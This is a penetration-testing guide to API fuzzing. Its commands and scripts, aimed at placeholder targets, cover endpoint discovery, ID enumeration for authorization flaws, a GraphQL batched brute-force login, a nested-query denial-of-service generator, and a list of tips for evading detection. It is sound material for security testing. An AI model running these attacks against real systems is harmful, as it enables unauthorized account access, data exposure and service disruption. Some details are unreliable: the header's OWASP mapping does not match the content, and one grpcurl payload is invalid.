# API Fuzzing

> **OWASP Mapping:** WSTG-INPV-01 — Testing for Reflected Cross-Site Scripting
> **OWASP Top 10:** A01:2021 Broken Access Control, A03:2021 Injection
> **CWE:** CWE-20 (Improper Input Validation)
> **Detection Risk:** Medium
> **Impact Risk:** Medium

---

## Strategic Overview

APIs present a concentrated attack surface because they expose application logic directly without the abstraction layer of a user interface. API fuzzing combines endpoint discovery, parameter mutation, and protocol-aware testing to systematically identify vulnerabilities that manual API testing may miss.

Modern applications expose REST, GraphQL, gRPC, and WebSocket APIs, each with distinct fuzzing considerations. Schema-based fuzzing leverages API specifications (OpenAPI, GraphQL introspection, protobuf definitions) to generate structurally valid but semantically malicious test cases, achieving deep coverage of business logic validation failures.

The shift toward API-first architectures means that API fuzzing is no longer optional -- it is a core pentesting activity that often yields the highest-impact findings.

## Technical Deep-Dive

### REST API Fuzzing

**Endpoint Discovery**

Before fuzzing parameters, discover all available endpoints:

```bash
# Wordlist-based endpoint discovery
ffuf -u "https://api.target.com/FUZZ" \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,201,204,301,302,401,403,405 \
  -H "Authorization: Bearer TOKEN"

# kiterunner for route-aware API discovery
kr scan https://api.target.com -w routes-large.kite -A=apiroutes-240128

# Version prefix fuzzing
ffuf -u "https://api.target.com/FUZZ/users" \
  -w <(printf "v1\nv2\nv3\napi\napi/v1\napi/v2\napi/v3\nrest\n") \
  -mc all -fc 404
```

**HTTP Method Fuzzing**

Test every discovered endpoint with all HTTP methods to find unintended functionality:

```bash
# Method fuzzing per endpoint
for method in GET POST PUT PATCH DELETE OPTIONS HEAD TRACE; do
  echo -n "$method /api/users: "
  curl -s -o /dev/null -w "%{http_code}" -X "$method" \
    -H "Authorization: Bearer TOKEN" \
    "https://api.target.com/api/users"
  echo
done

# ffuf method fuzzing
ffuf -u "https://api.target.com/api/users" \
  -X FUZZ \
  -w <(printf "GET\nPOST\nPUT\nPATCH\nDELETE\nOPTIONS\nHEAD\nTRACE\n") \
  -mc all -fc 405
```

**Parameter Mutation**

Once endpoints and methods are identified, fuzz parameter values:

```bash
# Fuzz user ID for IDOR
ffuf -u "https://api.target.com/api/users/FUZZ/profile" \
  -w <(seq 1 10000) \
  -H "Authorization: Bearer TOKEN" \
  -mc 200

# Fuzz JSON body fields
ffuf -u "https://api.target.com/api/users" -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"username":"test","role":"FUZZ"}' \
  -w <(printf "admin\nroot\nsuperadmin\nmanager\noperator\n") \
  -mc all -fc 400
```

### Schema-Based Fuzzing with Schemathesis

Schemathesis generates test cases from OpenAPI/Swagger specifications, automatically testing all documented endpoints with property-based testing.

**Installation:**

```bash
pip install schemathesis
```

**Basic Usage:**

```bash
# Run all checks against an OpenAPI spec
schemathesis run https://api.target.com/openapi.json --checks all

# Specify base URL if spec is local
schemathesis run ./openapi.yaml --base-url https://api.target.com --checks all

# Target specific endpoints
schemathesis run https://api.target.com/openapi.json \
  --endpoint "/api/users" --method POST --checks all

# Include authentication
schemathesis run https://api.target.com/openapi.json \
  --header "Authorization: Bearer TOKEN" --checks all

# Generate detailed report
schemathesis run https://api.target.com/openapi.json \
  --checks all --report
```

**Schemathesis Checks:**

| Check | What It Tests |
|-------|--------------|
| `not_a_server_error` | No 5xx responses |
| `status_code_conformance` | Response codes match spec |
| `content_type_conformance` | Content-Type matches spec |
| `response_schema_conformance` | Response body matches declared schema |
| `negative_data_rejection` | Invalid data is properly rejected |

**Advanced Schemathesis Usage:**

```bash
# Stateful testing (link operations for workflow testing)
schemathesis run https://api.target.com/openapi.json \
  --checks all --stateful=links

# Custom hypothesis settings for deeper fuzzing
schemathesis run https://api.target.com/openapi.json \
  --checks all --hypothesis-max-examples=500

# Output as JUnit XML for CI integration
schemathesis run https://api.target.com/openapi.json \
  --checks all --junit-xml=results.xml
```

### GraphQL Fuzzing

**Field Enumeration When Introspection Is Disabled**

When the standard introspection query is blocked, use clairvoyance to reconstruct the schema:

```bash
# Install clairvoyance
pip install clairvoyance

# Run field enumeration
clairvoyance https://target.com/graphql -o schema.json \
  -w /usr/share/seclists/Discovery/Web-Content/graphql-field-names.txt

# Use the discovered schema for targeted fuzzing
```

**Argument Type Fuzzing**

Test GraphQL field arguments with unexpected types:

```graphql
# Original query
query { user(id: 1) { name email } }

# Type confusion
query { user(id: "1") { name email } }
query { user(id: true) { name email } }
query { user(id: null) { name email } }
query { user(id: -1) { name email } }
query { user(id: 99999999) { name email } }
query { user(id: 0) { name email } }
```

**Nested Query Depth Fuzzing**

Test for denial of service through deeply nested queries:

```graphql
# Depth-based resource exhaustion
query {
  user(id: 1) {
    friends {
      friends {
        friends {
          friends {
            friends {
              name
            }
          }
        }
      }
    }
  }
}
```

```bash
# Generate progressively deeper queries
python3 -c "
depth = 50
q = 'query { '
for i in range(depth):
    q += 'friends { '
q += 'name '
for i in range(depth):
    q += '} '
q += '}'
print(q)
" | curl -X POST -H "Content-Type: application/json" \
  -d "{\"query\": \"$(cat)\"}" https://target.com/graphql
```

**Batch Query Fuzzing for Brute Force**

Some GraphQL implementations allow batched queries, enabling brute force that bypasses per-request rate limiting:

```json
[
  {"query": "mutation { login(user:\"admin\", pass:\"password1\") { token } }"},
  {"query": "mutation { login(user:\"admin\", pass:\"password2\") { token } }"},
  {"query": "mutation { login(user:\"admin\", pass:\"password3\") { token } }"}
]
```

```bash
# Generate batch login attempts
python3 -c "
import json
passwords = open('passwords.txt').read().splitlines()
batch = []
for p in passwords[:100]:  # batch of 100
    batch.append({'query': f'mutation {{ login(user:\"admin\", pass:\"{p}\") {{ token }} }}'})
print(json.dumps(batch))
" | curl -X POST -H "Content-Type: application/json" \
  -d @- https://target.com/graphql
```

### gRPC Fuzzing

**Service Discovery via Reflection**

```bash
# List available services
grpcurl -plaintext target.com:50051 list

# Describe a specific service
grpcurl -plaintext target.com:50051 describe myapp.UserService

# Describe a message type
grpcurl -plaintext target.com:50051 describe myapp.GetUserRequest
```

**Protobuf Field Mutation**

```bash
# Normal request
grpcurl -plaintext -d '{"user_id": 1}' target.com:50051 myapp.UserService/GetUser

# Type boundary testing
grpcurl -plaintext -d '{"user_id": 0}' target.com:50051 myapp.UserService/GetUser
grpcurl -plaintext -d '{"user_id": -1}' target.com:50051 myapp.UserService/GetUser
grpcurl -plaintext -d '{"user_id": 2147483647}' target.com:50051 myapp.UserService/GetUser
grpcurl -plaintext -d '{"user_id": 9999999999}' target.com:50051 myapp.UserService/GetUser

# String field fuzzing
grpcurl -plaintext -d '{"username": "A"*10000}' target.com:50051 myapp.UserService/CreateUser
```

### BOLA/BFLA Fuzzing

Broken Object Level Authorization (BOLA) and Broken Function Level Authorization (BFLA) are the most common API vulnerabilities. Systematic fuzzing catches them:

```bash
# BOLA: enumerate IDs across all endpoints that accept identifiers
# As User A, access User B's resources
for id in $(seq 1 1000); do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer USER_A_TOKEN" \
    "https://api.target.com/api/users/$id/documents")
  if [ "$status" = "200" ]; then
    echo "BOLA: Accessible user $id documents"
  fi
done

# BFLA: test admin endpoints with regular user credentials
ffuf -u "https://api.target.com/api/admin/FUZZ" \
  -H "Authorization: Bearer REGULAR_USER_TOKEN" \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,201,204
```

### Content-Type Fuzzing

Switching content types can bypass input validation that only applies to one format:

```bash
# Original JSON request
curl -X POST -H "Content-Type: application/json" \
  -d '{"user":"admin","pass":"test"}' \
  https://api.target.com/login

# Same data as form-encoded
curl -X POST -H "Content-Type: application/x-www-form-urlencoded" \
  -d "user=admin&pass=test" \
  https://api.target.com/login

# Same data as XML
curl -X POST -H "Content-Type: application/xml" \
  -d '<root><user>admin</user><pass>test</pass></root>' \
  https://api.target.com/login

# Same data as multipart
curl -X POST -F "user=admin" -F "pass=test" \
  https://api.target.com/login
```

### Rate Limit Discovery

```bash
# Incremental rate fuzzing to find the threshold
for rate in 10 20 50 100 200 500 1000; do
  echo -n "Rate $rate/s: "
  start=$(date +%s%N)
  blocked=0
  for i in $(seq 1 $rate); do
    code=$(curl -s -o /dev/null -w "%{http_code}" \
      "https://api.target.com/api/endpoint")
    if [ "$code" = "429" ]; then
      blocked=$((blocked + 1))
    fi
  done
  elapsed=$(( ($(date +%s%N) - start) / 1000000 ))
  echo "$blocked blocked in ${elapsed}ms"
  sleep 60  # wait for rate limit window reset
done
```

### Burp Suite for API Fuzzing

**Importing OpenAPI Specs:**

1. Burp Dashboard > New scan > Select "Crawl" or import via Target > Site map
2. Alternatively: paste the OpenAPI JSON/YAML URL into Burp's browser
3. Burp parses the spec and populates endpoints in the site map
4. Right-click endpoints > Send to Intruder for targeted fuzzing

**Intruder for API Fuzzing:**

Configure Intruder with JSON-aware payload positions:

```
POST /api/users HTTP/1.1
Host: api.target.com
Content-Type: application/json
Authorization: Bearer TOKEN

{"username":"test","role":"[PAYLOAD]","email":"test@test.com"}
```

Use payload sets:
- Simple list: admin, superadmin, root, manager
- Numbers: sequential for ID enumeration
- Recursive grep: extract values from responses for chained testing

### Tools Summary

| Tool | Best For | Protocol Support |
|------|----------|-----------------|
| kiterunner | API endpoint discovery | REST |
| Schemathesis | Schema-based comprehensive testing | REST (OpenAPI) |
| restler-fuzzer | Stateful API fuzzing | REST (OpenAPI) |
| ffuf | Fast endpoint/parameter fuzzing | REST, GraphQL |
| clairvoyance | GraphQL schema recovery | GraphQL |
| grpcurl | gRPC service testing | gRPC |
| Burp Intruder | Targeted API parameter fuzzing | All HTTP-based |

## Detection & Mitigation Awareness

**Detection Indicators:**
- Sequential ID enumeration patterns in access logs
- Unusual Content-Type headers for specific endpoints
- High volume of 400/401/403 responses from single client
- GraphQL batch queries with many operations
- gRPC reflection requests from external sources

**Evasion Considerations:**
- Randomize ID order instead of sequential enumeration
- Add jitter between requests to avoid pattern detection
- Use legitimate-looking User-Agent strings
- For GraphQL batching, vary batch sizes to avoid fixed-size detection
- Rotate tokens if the application issues short-lived access tokens

## Cross-References

- [REST API Testing](../09-api-and-modern-stack/rest-api-testing.md) -- comprehensive REST API security testing
- [GraphQL Attacks](../09-api-and-modern-stack/graphql-attacks.md) -- GraphQL-specific attack techniques
- [Parameter and Input Fuzzing](parameter-and-input-fuzzing.md) -- general parameter fuzzing methodology
- [Fuzzing Fundamentals](fuzzing-fundamentals.md) -- fuzzing theory and lifecycle

## References

- OWASP API Security Top 10 (https://owasp.org/www-project-api-security/)
- Schemathesis Documentation (https://schemathesis.readthedocs.io/)
- kiterunner (https://github.com/assetnote/kiterunner)
- RESTler (https://github.com/microsoft/restler-fuzzer)
- clairvoyance (https://github.com/nikitastupin/clairvoyance)
- grpcurl (https://github.com/fullstorydev/grpcurl)
- OWASP Testing Guide: WSTG-INPV-01 (https://owasp.org/www-project-web-security-testing-guide/)
